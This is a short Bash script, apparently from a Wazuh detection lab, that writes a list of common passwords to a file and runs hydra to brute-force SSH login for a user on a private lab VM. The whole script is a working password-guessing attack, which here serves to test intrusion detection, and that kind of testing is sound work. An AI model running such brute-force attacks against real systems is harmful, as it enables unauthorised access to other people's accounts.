#!/bin/bash
# Lab Wazuh - brute force SSH controlado contra a VM alvo
ALVO="192.168.56.103"
USUARIO="hacker"

cat > senhas.txt <<EOF
123456
987654
superman
root123
gogle123qwe
flowers
master
shadow
sunshine
loveme
abcdef
world
password
monkey
welcome
abcd123
dragon
111111
senha
00000
iloveyou
qwerty123
54321
senha
admin
root
teste
qwerty
EOF

echo "[*] Iniciando brute force em $ALVO (usuario: $USUARIO)..."
hydra -l "$USUARIO" -P senhas.txt ssh://"$ALVO" -t 4 -V
